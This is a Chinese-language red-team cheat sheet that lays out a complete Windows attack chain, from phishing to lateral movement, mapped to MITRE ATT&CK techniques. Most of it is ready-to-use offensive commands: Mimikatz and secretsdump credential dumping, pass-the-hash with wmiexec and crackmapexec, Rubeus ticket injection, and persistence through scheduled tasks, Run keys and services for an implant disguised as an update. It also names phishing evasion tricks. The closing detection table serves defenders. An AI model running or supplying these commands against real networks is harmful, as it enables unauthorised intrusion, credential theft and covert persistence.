# 钓鱼到横向移动 — 完整攻击链

## 链条概览
```
钓鱼邮件 → 初始执行 → 本地侦察 → 权限提升
→ 凭证获取 → 持久化 → 横向移动 → 数据外泄
```

---

## 阶段1：初始访问 (T1566 + T1190)

### 钓鱼投递
- **载体**: 恶意附件（.docm/.xlsx 宏/LNK/ISO/ZIP）或钓鱼链接
- **社工**: 伪装成发票/HR通知/IT通知/快递单
- **绕过**: HTML 走私、Cloudflare Worker 中转、合法云存储托管 payload

### 初始执行流程
```
受害者打开附件
→ mshta.exe / wscript.exe / regsvr32.exe 执行 dropper
→ PowerShell 下载 stage2
→ 内存驻留 shellcode / 反射 DLL 注入
```

**关键 TTP**: T1566.001 / T1204.002 / T1059.001 / T1218

---

## 阶段2：本地侦察 (T1082 + T1016 + T1033)

```powershell
whoami /all
net user & net localgroup administrators
ipconfig /all & arp -a
netstat -ano | findstr ESTABLISHED
systeminfo | findstr /B /C:"OS" /C:"Domain"
```

**目标**: 确认当前权限、域环境、网络拓扑

---

## 阶段3：权限提升 (T1068 + T1134)

| 方法 | 条件 | 工具 |
|------|------|------|
| Token 劫持 | SeImpersonatePrivilege | PrintSpoofer/GodPotato |
| 不安全服务路径 | 服务路径含空格 | sc.exe |
| AlwaysInstallElevated | 注册表键 =1 | msiexec |
| UAC Bypass | 中等完整性 | fodhelper/eventvwr |
| 内核漏洞 | 老旧系统 | CVE-2021-34527 等 |

---

## 阶段4：凭证获取 (T1003)

```
Mimikatz sekurlsa::logonpasswords  → 明文/NTLM hash
Impacket secretsdump               → SAM/NTDS.dit
BloodHound + SharpHound             → 域路径分析
Kerberoasting                       → 服务账号 TGS hash 离线破解
AS-REP Roasting                     → 不需预认证账号
```

---

## 阶段5：横向移动 (T1021)

```bash
# Pass-the-Hash
wmiexec.py -hashes :NTLM_HASH DOMAIN/USER@TARGET
crackmapexec smb SUBNET/24 -u USER -H HASH --shares

# 票据传递 (Pass-the-Ticket)
Rubeus.exe asktgt /user:svcaccount /rc4:HASH
Rubeus.exe ptt /ticket:base64_ticket

# RDP
mstsc /v:TARGET  # 有凭证时
```

---

## 阶段6：持久化 (T1053 + T1547)

```powershell
# 计划任务
schtasks /create /tn "WinUpdate" /tr "C:\implant.exe" /sc onlogon /ru SYSTEM

# 注册表
reg add HKCU\...\Run /v Update /d "C:\implant.exe"

# 服务
sc create BackupSvc binPath= "C:\implant.exe" start= auto
```

---

## 每阶段检测点

| 阶段 | 检测点 | 事件ID |
|------|--------|--------|
| 初始执行 | 异常父进程链(Office→PS) | Sysmon 1 |
| 侦察 | whoami/net 命令执行 | Sysmon 1 / 4688 |
| 提权 | Token 滥用 / UAC 绕过 | 4672 / 4673 |
| 凭证获取 | LSASS 进程访问 | Sysmon 10 / 4663 |
| 横向 | SMB Type3 登录 | 4624 Type3 |
| 持久化 | 计划任务创建 | 4698 |
| 外泄 | 大量 DNS 查询/异常外联 | Sysmon 3 / DNS日志 |

---

## 参考 ATT&CK
T1566 / T1204 / T1059 / T1082 / T1068 / T1134 / T1003 / T1021 / T1053 / T1547 / T1041
